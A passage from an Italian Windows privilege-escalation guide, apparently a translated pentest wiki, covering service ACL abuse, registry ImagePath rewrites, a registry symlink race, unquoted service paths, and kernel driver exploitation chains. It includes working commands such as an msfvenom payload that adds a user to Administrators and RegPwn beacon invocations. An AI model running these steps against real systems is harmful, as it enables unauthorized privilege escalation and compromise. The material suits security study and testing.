icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Cerca ACL pericolose assegnate a **`Everyone`**, **`BUILTIN\Users`** o **`Authenticated Users`**, in particolare **`(F)`**, **`(M)`**, o **`(W)`** sull'eseguibile del servizio o sulla directory che lo contiene. Una procedura pratica per sfruttare la vulnerabilità è:<sup>[[27]](#references)</sup>

1. Verifica l'account del servizio e il percorso dell'eseguibile con `sc qc <service_name>`.
2. Verifica che il file binario sia scrivibile con `icacls <path>`.
3. Sostituisci il file binario del servizio con un payload o un file binario di servizio dannoso valido.
4. Riavvia il servizio con `sc stop <service_name> && sc start <service_name>` (oppure attendi un riavvio del sistema o l'attivazione di un trigger del servizio).

Controlli automatizzati utili:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Se il servizio non consente a un utente normale di riavviarlo, verifica se si avvia automaticamente all'avvio del sistema, se dispone di un'azione di ripristino che lo riavvia oppure se l'applicazione che lo utilizza può attivarlo indirettamente.

Un EXE di servizio scrivibile potrebbe essere ancora bloccato dal processo in esecuzione. Se un **servizio .NET Framework** ha un `<service>.exe.config` adiacente scrivibile, una configurazione malformata può causare l'arresto anomalo del CLR al riavvio successivo, rilasciando l'EXE prima che venga eseguito `Main()`. Una volta terminato il processo, è possibile sostituire il binario; l'esecuzione dipende comunque da un successivo avvio del servizio. Questa è un’alternativa al [dirottamento della configurazione di AppDomainManager](dll-hijacking/index.html), che usa il file di configurazione scrivibile senza sostituire l’EXE. Anche la sostituzione del binario richiede l’accesso in scrittura all’EXE e una sostituzione gestita necessita di una configurazione valida per avviarsi.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Autorizzazioni di modifica del registro dei servizi

Dovresti verificare se puoi modificare una chiave del registro di un servizio.\
Puoi **verificare** le tue **autorizzazioni** sulla **chiave del registro** di un servizio eseguendo:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Il test delle autorizzazioni originale era formulato così:

Verifica se **Authenticated Users** o **NT AUTHORITY\INTERACTIVE** dispongono delle autorizzazioni `FullControl`. In tal caso, è possibile modificare il file binario eseguito dal servizio.

Verifica se **Authenticated Users** o **NT AUTHORITY\INTERACTIVE** dispongono di autorizzazioni del Registro che consentono la scrittura su una determinata chiave del servizio. Una voce ACL, da sola, non dimostra l'accesso effettivo: contano le voci di negazione, il token corrente e le autorizzazioni ereditate. I diritti sulla chiave del Registro sono distinti dai diritti `SERVICE_CHANGE_CONFIG` e `SERVICE_START` sull'oggetto del servizio. Per l'escalation servono inoltre un campo della configurazione del servizio utilizzabile, un modo per avviare il servizio e un'identità del servizio con privilegi maggiori. Consulta la [documentazione sui diritti delle chiavi del Registro](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) e il [riferimento sui diritti di accesso ai servizi](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) di Microsoft.

Per modificare il percorso del file binario eseguito:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Race condition su un collegamento simbolico del Registro per scrivere un valore arbitrario in HKLM (ATConfig)

Alcune funzionalità di accessibilità di Windows creano chiavi **ATConfig** per utente, che vengono successivamente copiate da un processo **SYSTEM** in una chiave di sessione HKLM. Una **race condition su un collegamento simbolico** del Registro può reindirizzare tale scrittura privilegiata a **qualsiasi percorso HKLM**, consentendo di scrivere valori **arbitrari** in HKLM.<sup>[[18]](#references)</sup>

Percorsi delle chiavi (esempio: tastiera su schermo `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` elenca le funzionalità di accessibilità installate.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` archivia la configurazione controllata dall'utente.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` viene creata durante l'accesso o il passaggio al desktop protetto ed è scrivibile dall'utente.

Procedura di abuso (CVE-2026-24291 / ATConfig):

1. Imposta il valore **ATConfig in HKCU** che vuoi venga scritto da SYSTEM.
2. Attiva la copia nel desktop protetto (ad es., **LockWorkstation**), avviando così il flusso del broker AT.
3. **Vinci la race condition** impostando un **oplock** su `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; quando scatta l'oplock, sostituisci la chiave **ATConfig di sessione HKLM** con un **collegamento del Registro** a una chiave HKLM protetta.
4. SYSTEM scrive il valore scelto dall'autore dell'attacco nel percorso HKLM reindirizzato.

Una volta ottenuta la possibilità di scrivere valori arbitrari in HKLM, passa all'escalation dei privilegi locali sovrascrivendo i valori di configurazione dei servizi:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/riga di comando)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Scegli un servizio che un utente normale possa avviare (ad es., **`msiserver`**) e avvialo dopo la scrittura. **Nota:** l'implementazione pubblica dell'exploit **blocca la workstation** durante la race condition.

Strumenti di esempio (RegPwn BOF / autonomo):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Autorizzazioni AppendData/AddSubdirectory del Registro dei servizi

Se disponi di questa autorizzazione su un registro, significa che **puoi creare sottochiavi del registro**. Nel caso dei servizi Windows, questo è **sufficiente per eseguire codice arbitrario:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Percorsi dei servizi senza virgolette

Se il percorso di un eseguibile non è racchiuso tra virgolette, Windows proverà a eseguire ogni percorso che termina prima di uno spazio.

Ad esempio, per il percorso `C:\Program Files\Some Folder\Service.exe`, Windows proverà a eseguire:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Elenca tutti i percorsi dei servizi senza virgolette, escludendo quelli appartenenti ai servizi Windows integrati:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Puoi rilevare e sfruttare** questa vulnerabilità con Metasploit: `exploit/windows/local/trusted\_service\_path` Puoi creare manualmente un file binario del servizio con Metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Azioni di ripristino

Windows consente agli utenti di specificare le azioni da eseguire in caso di errore di un servizio. Questa funzionalità può essere configurata in modo da puntare a un file binario. Se questo file binario può essere sostituito, potrebbe essere possibile elevare i privilegi. Ulteriori dettagli sono disponibili nella [documentazione ufficiale](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Destinazioni degli script delle attività pianificate

Per un'attività abilitata che esegue `cmd.exe /c` con un file `.bat` o `.cmd`, controlla lo script indicato negli **argomenti dell'azione** , oltre a `cmd.exe`. Lo stesso vale per l'argomento file esplicito di un interprete, ad esempio `-File` di PowerShell. Se un file batch pianificato contiene una chiamata letterale a PowerShell `-File`, controlla anche l'ACL dello script a cui fa riferimento; variabili, condizioni e concatenazioni di comandi richiedono un'analisi manuale. Uno script o una directory padre modificabili dal chiamante costituiscono una pista per l'esecuzione tra account solo se il principal configurato per l'attività è diverso dal chiamante e l'attività raggiunge effettivamente quell'azione. Un'ACL che consente solo l'aggiunta può essere rilevante per gli script, ma un `exit` precedente o un altro flusso di controllo potrebbe rendere irraggiungibili le righe aggiunte. Prima di affermare che è possibile elevare i privilegi, verifica le ACL effettive, il [contesto di esecuzione dell'attività](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), la directory di lavoro, il trigger e i criteri di controllo delle applicazioni. L'inventario non deve modificare lo script né avviare l'attività.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Flussi denominati nei file accessibili

In NTFS, un file leggibile può avere un flusso denominato `:$DATA`, il cui contenuto non viene mostrato da un normale elenco di directory. Per un insieme piccolo e pertinente di backup o file di configurazione accessibili, controlla **i nomi e le dimensioni** dei flussi prima di aprirne il contenuto; Windows li espone tramite [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), e PowerShell tramite [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Un nome di flusso che suggerisce la presenza di un segreto è solo un indizio. Verifica l'accesso effettivo in lettura al file, il supporto del filesystem per i flussi, se il flusso contiene credenziali utilizzabili e a quale account consentono effettivamente di autenticarsi. Durante l'enumerazione ordinaria, evita scansioni ricorsive dei flussi e di stamparne il contenuto.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Input di supporto pianificati di Windows Driver Kit

Windows Driver Kit, disponibile facoltativamente, include `StandaloneRunner.exe`, che può usare `command.txt`, `reboot.rsf` e un file di progetto `working\rsf.rsf` dalla propria directory di esecuzione. Un'attività pianificata o un servizio che avvia questo programma di supporto con un account privilegiato può trasformare l'accesso in scrittura a basso privilegio su questi input nell'esecuzione di comandi nel contesto di quell'account, anche se il file eseguibile del programma è protetto. Verifica quale processo privilegiato li utilizza e che **entrambi** i file ausiliari possano essere creati o modificati; individuare il programma di supporto da solo non è sufficiente.

Per un'attività pianificata, esamina il [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) dell'azione e gli ACL dei due percorsi dei file ausiliari. Se l'attività non specifica una directory di lavoro, quella dell'eseguibile è solo un indizio da verificare, non la prova della posizione da cui l'attività legge i suoi input. È inoltre necessario soddisfare il prerequisito del file di lavoro del progetto. Controlla l'effettivo account dell'attività, invece di presumere che venga eseguita come SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Applicazioni

### <span class="translation-source-anchor" id="installed-applications"></span>Applicazioni installate

Controlla le **autorizzazioni sui file binari** (potresti riuscire a sovrascriverne uno e a elevare i privilegi) e quelle sulle **cartelle** ([DLL Hijacking](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Percorso di riparazione dell'agente Windows di Checkmk

[CVE-2024-0670](https://checkmk.com/werk/16361) riguarda le versioni meno recenti degli agenti Windows di Checkmk, che scrivevano file di comandi in `C:\Windows\Temp` e poi eseguivano un file preesistente protetto dalla scrittura quando la sostituzione non riusciva. Il fornitore ha corretto il problema nelle versioni 2.1.0p40, 2.2.0p23, 2.3.0b1 e 2.4.0b1. Controlla la versione completa della patch installata e se l'operazione dell'agente interessata può essere eseguita; un'indicazione che riporta solo il ramo, come `2.1`, non consente di stabilire l'esposizione. L'enumerazione può esaminare la versione, lo stato del servizio e le autorizzazioni di Temp senza creare file né attivare comandi dell'agente.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Verifica del servizio SAML di ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) riguardava la build 6210 e le versioni precedenti di ADSelfService Plus; il fornitore ha corretto il problema nella build 6211. È rilevante solo se SAML SSO **è o è stato** abilitato. Una voce di prodotto installato o il percorso di un servizio sono quindi indizi, non una valutazione definitiva della vulnerabilità: verifica la build esatta, la cronologia della configurazione SAML, la raggiungibilità del servizio in rete e l'account con cui viene eseguito. L'esecuzione di codice tramite il servizio eredita i privilegi di quell'account; l'esecuzione con privilegi SYSTEM richiede un'istanza avviata come SYSTEM. Un file `OfflineBackup_*.ezip` leggibile nella directory Backup del prodotto costituisce un indizio distinto relativo a un backup crittografato, non la prova della presenza di credenziali utilizzabili né di questa vulnerabilità SAML. Durante la normale enumerazione, annotane il percorso e i diritti di accesso senza estrarne il contenuto.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Confini tra controller Jenkins e account di dominio

Su un controller Jenkins Windows, distingui il permesso di creare o configurare un job da quello di avviarlo: [Jenkins documenta questi diritti separatamente come `Job/Create`, `Job/Configure` e `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Una pianificazione configurata o un trigger remoto può offrire un'altra modalità di compilazione, ma verifica che sia abilitata e che la compilazione venga effettivamente eseguita. L'esecuzione avviene con l'identità del controller o dell'agente selezionato; una credenziale archiviata è utilizzabile solo se il job può accedere al suo ambito. Esamina separatamente l'accesso ai metadati di `JENKINS_HOME`: Jenkins conserva le credenziali e le chiavi di crittografia in `credentials.xml`, `secrets/hudson.util.Secret` e `secrets/master.key` ([archiviazione dei segreti di Jenkins](https://www.jenkins.io/doc/developer/security/secrets/)). La loro sola presenza non rivela una password; verifica **l'accesso in lettura ai file richiesti** e un percorso distinto per il riutilizzo dell'account, senza stampare segreti in output condivisi. Se quell'account dispone del diritto di scrittura su `scriptPath` dell'oggetto utente AD, verifica che il percorso dello script sia scrivibile e che esista un accesso effettivo o un processo pianificato che venga eseguito come utente di destinazione, prima di considerarlo un'esecuzione come un altro utente. Un ulteriore controllo dei gruppi richiede la verifica separata dei diritti AD effettivi.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Identità degli agenti self-hosted di Azure Pipelines

Per un progetto Azure DevOps Server o Azure Pipelines, distingui l'autorizzazione a **creare o modificare** una pipeline da quella di **accodarla** e usare il pool di agenti selezionato; [Microsoft documenta separatamente le autorizzazioni delle pipeline](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) e [l'autorizzazione dei pool](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops). Se un account con privilegi inferiori può inviare un passaggio script ed eseguire la pipeline su un agente Windows self-hosted, il passaggio viene eseguito come [account del sistema operativo configurato per l'agente](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Verifica la pipeline esatta, le restrizioni su branch e risorse, il pool autorizzato, il job eseguibile e l'identità del servizio dell'agente prima di affermare che vi sia un passaggio a un altro utente o a SYSTEM. Un agente installato, un ruolo di progetto o l'accesso in scrittura al repository, da soli, costituiscono soltanto un indizio; esamina le autorizzazioni e i metadati locali del servizio senza avviare una compilazione durante l'enumerazione passiva.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Credenziali di Microsoft Entra Connect Sync

[Microsoft distingue](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) l'**account del servizio ADSync**, che esegue il servizio di sincronizzazione e accede al relativo database SQL, dall'**account del connettore AD DS**, le cui autorizzazioni nella directory dipendono dalle funzionalità di sincronizzazione configurate. Le credenziali del connettore sono archiviate in forma crittografata nel database, con materiale crittografico [protetto da DPAPI nell'ambito dell'account del servizio ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). La sola presenza di un servizio di sincronizzazione installato, di un gruppo dal nome che suggerisce privilegi amministrativi locali o dell'accesso al database non dimostra che una credenziale sia decifrabile né che sia possibile elevare i privilegi nel dominio. Esamina separatamente i diritti effettivi di lettura del database, l'accesso all'account del servizio e alle chiavi, la disposizione dell'installazione e di SQL, l'identità configurata del connettore e i privilegi AD effettivi di tale identità. L'enumerazione ordinaria dovrebbe mostrare solo metadati del servizio e degli accessi, senza interrogare né stampare i segreti archiviati.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Autorizzazioni delle DLL di supporto dei driver di stampa

Un driver di stampa installato può conservare DLL di supporto in `C:\ProgramData` e caricarle in un processo di stampa con privilegi più elevati. Esamina le ACL della directory esatta del driver e delle DLL, incluse le directory principali e i punti di rianalisi, anche se l'enumerazione WMI delle stampanti è negata. Per il [problema CVE-2019-19363 relativo al driver di stampa Ricoh](https://www.ricoh.com/info/2020/0122_1), il percorso segnalato era `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [la divulgazione originale](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) descrive il caricamento di DLL da parte di `PrintIsolationHost.exe`. Un ACL scrivibile è solo un indizio: verifica l’effettivo accesso in scrittura dopo le voci di diniego, che il driver pertinente sia installato e carichi il file con un’identità privilegiata e se il driver aggiornato del fornitore o il programma di sicurezza abbiano corretto l’installazione. Non dedurre la presenza di una vulnerabilità dal solo nome della directory o dalla versione del driver.

### <span class="translation-source-anchor" id="write-permissions"></span>Permessi di scrittura

Verifica se puoi modificare un file di configurazione per leggere un file speciale oppure modificare un file binario che verrà eseguito con un account di amministratore (attività pianificate).

Un modo per individuare permessi deboli su cartelle/file nel sistema è eseguire:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Persistenza/esecuzione tramite caricamento automatico dei plug-in di Notepad++

Notepad++ carica automaticamente qualsiasi DLL di plug-in presente nelle sottocartelle `plugins`. Se è presente un’installazione portatile o copiata scrivibile, inserire un plug-in malevolo consente l’esecuzione automatica di codice all’interno di `notepad++.exe` a ogni avvio (anche da `DllMain` e dai callback dei plug-in).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Esecuzione all’avvio

**Verifica se puoi sovrascrivere una voce del registro o un file binario che verrà eseguito da un altro utente.**\
**Leggi** la **pagina seguente** per saperne di più sulle **posizioni di esecuzione automatica interessanti per elevare i privilegi**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Driver

Per le primitive di corruzione della memoria nei driver e gli utilizzi successivi alla primitiva, consulta l’[indice delle ricerche sul kernel di Windows](../../binary-exploitation/windows-kernel-exploitation/README.md). Le race condition nelle operazioni sui file e i bug nei controlli di accesso sono elencati qui sotto.

Cerca driver **di terze parti insoliti/vulnerabili**

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Se un driver espone una primitiva arbitraria di lettura/scrittura nel kernel (frequente nei gestori IOCTL progettati male), puoi elevare i privilegi sottraendo direttamente un token SYSTEM dalla memoria del kernel.<sup>[[13]](#references)</sup> Consulta qui la tecnica passo passo:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Materiale correlato sullo sfruttamento del kernel di Windows:

Per un caso di ring buffer in modalità kernel con registri di lettura/scrittura modificabili dall’utente, consulta la [variante USB MIDI con flusso in loop](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Per i bug di race condition in cui la chiamata vulnerabile apre un percorso Object Manager controllato dall’aggressore, rallentare deliberatamente la ricerca (usando componenti di lunghezza massima o catene di directory profonde) può estendere la finestra da microsecondi a decine di microsecondi:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>UAF di code cancel-safe, divulgazioni del paged pool e pivot tramite I/O ring

Alcune catene LPE del kernel di Windows possono essere costruite combinando due bug singolarmente deboli: una **race condition sulla durata di una coda cancel-safe** che libera una richiesta/CBD mentre il lock della coda è ancora acquisito e una **divulgazione dovuta al rilascio del lock prima della copia** che rivela un’allocazione liberata del paged pool durante `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Note di audit e sfruttamento:

- **Libera mentre il lock è acquisito e annulla in seguito**: cerca un percorso di successo che esegua **Acquire -> CompleteRequest/free -> Release** mentre il percorso di annullamento esegue **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Se il percorso di successo raggiunge `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` prima di rilasciare il lock CBDQ/CSQ, un thread bloccato in `NtCancelIoFileEx -> IopCsqCancelRoutine` può riprendere in seguito e passare un `PFLT_CALLBACK_DATA` già liberato al callback di rimozione del driver.
- **Riutilizza l’oggetto della coda liberato** con un’allocazione del paged pool controllata dall’aggressore e della stessa dimensione. Le voci della coda dati di `NPFS` sono utili perché il payload e le dimensioni sono controllabili e in seguito è possibile esaminarle con operazioni di lettura/peek sulla pipe. Se l’oggetto liberato contiene collegamenti a una lista, sovrascrivili con un **elenco circolare di nodi di richiesta fittizi in memoria utente** , in modo che il driver elabori ripetutamente strutture di richiesta definite dall’aggressore invece di terminare alla testa originale della lista.
- **Trasforma una scrittura prevedibile**: se la richiesta fittizia reindirizza un puntatore di contesto annidato usato dalle scritture di gestione (timestamp / QPC / campi adiacenti al contatore di riferimenti), potresti ottenere una scrittura nel kernel **con indirizzo controllabile ma valore non controllabile** . In tal caso, puntate al campo **length/size** di un oggetto del pool sprayato, invece che a un puntatore finale a codice/dati, quindi enumerate lo spray finché l'oggetto corrotto non produce una **lettura fuori dai limiti dal pool paginato**.
- **Schema di divulgazione sfruttabile tramite race**: qualsiasi chiamata di sistema che esegue `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` è un candidato promettente. L'affidabilità aumenta quando l'attaccante può ingrandire il buffer copiato (per esempio aggiungendo molte voci di elenco/risorse che aumentano la dimensione finale dell'allocazione del serializzatore), perché una copia più lunga amplia la finestra di sostituzione senza necessariamente mandare in crash la macchina.
- **Obiettivi di refill ricchi di puntatori**: gli array di buffer registrati di **I/O ring** di Windows sono ottimi obiettivi per la divulgazione, perché la dimensione nel pool paginato è controllata dall'attaccante (`8 * regBufferCnt`) e ogni elemento è un puntatore del kernel a un `_IOP_MC_BUFFER_ENTRY`. Fate trapelare uno di questi array, recuperate il `IORING_OBJECT` circostante, quindi corrompete **`RegBuffers`** e **`RegBuffersCount`** , in modo che le operazioni successive dell'I/O ring usino voci contraffatte dall'attaccante e consentano letture/scritture arbitrarie nel kernel. Se l'unica scrittura disponibile produce un byte stabile (per esempio da `KUSER_SHARED_DATA+0x14`), usate **scritture non allineate sovrapposte** per creare un puntatore utente con byte ripetuti, ad esempio `0x0101010101010101`, mappatelo con `VirtualAlloc`, e collocatevi l'array di buffer registrati contraffatto.<sup>[[30]](#references)</sup>

Indicatori utili per il debugging:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Una volta ottenute lettura/scrittura arbitrarie nel kernel tramite l'I/O ring corrotto, sottraete un token SYSTEM usando la procedura standard successiva all'ottenimento della primitiva:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Primitive di corruzione della memoria degli hive del Registro

Le vulnerabilità moderne degli hive permettono di predisporre layout deterministici, sfruttare discendenti scrivibili di HKLM/HKU e trasformare la corruzione dei metadati in overflow del pool paginato del kernel senza un driver personalizzato. Scoprite qui l'intera catena:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Confusione di tipo in modalità diretta di `RtlQueryRegistryValues` tramite percorsi controllati dall'attaccante

Alcuni driver accettano un percorso del Registro dall'area utente, verificano soltanto che sia una stringa UTF-16 valida e poi chiamano `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` con `RTL_QUERY_REGISTRY_DIRECT` e una variabile scalare sullo stack, come `int readValue`. Se manca `RTL_QUERY_REGISTRY_TYPECHECK`, `EntryContext` viene interpretato in base al **tipo effettivo** del valore nel Registro, non al tipo previsto dallo sviluppatore.

Questo crea due primitive utili:<sup>[[24]](#references)[[25]](#references)</sup>

- **Confused deputy / oracolo**: un percorso assoluto `\Registry\...` controllato dall'utente permette al driver di interrogare chiavi scelte dall'attaccante, rivelarne l'esistenza tramite codici di ritorno/log e, talvolta, leggere valori a cui il chiamante non potrebbe accedere direttamente.
- **Corruzione della memoria del kernel**: una destinazione scalare come `&readValue` viene interpretata erroneamente come `REG_QWORD`, `UNICODE_STRING` o buffer binario di dimensione variabile, a seconda del tipo del valore nel Registro.

Note pratiche per lo sfruttamento:

- **Mitigazione di Windows 8 e versioni successive**: se la query raggiunge un **hive non attendibile** con `RTL_QUERY_REGISTRY_DIRECT` ma senza `RTL_QUERY_REGISTRY_TYPECHECK`, i chiamanti nel kernel subiscono un crash con `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Per mantenere sfruttabile la vulnerabilità, cercate **chiavi scrivibili dall'attaccante all'interno di hive di sistema attendibili** , invece di predisporre i valori in `HKCU`.
- **Preparazione in un hive attendibile**: usate NtObjectManager per enumerare i discendenti scrivibili di `\Registry\Machine`, quindi ripetete la scansione con un token **a bassa integrità** duplicato per trovare le chiavi accessibili da contesti sandbox:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: una scrittura diretta di 8 byte in un `int` di 4 byte corrompe i dati adiacenti sullo stack e può sovrascrivere parzialmente un puntatore a callback/funzione vicino.
- **`REG_SZ` / `REG_EXPAND_SZ`**: in modalità diretta, `EntryContext` deve puntare a una `UNICODE_STRING`. Se il codice carica prima un `REG_DWORD` controllato dall'attaccante in una variabile scalare sullo stack e poi riutilizza lo stesso buffer per leggere una stringa, l'attaccante controlla `Length`/`MaximumLength` e può influenzare parzialmente il puntatore `Buffer`, ottenendo una scrittura nel kernel parzialmente controllata.
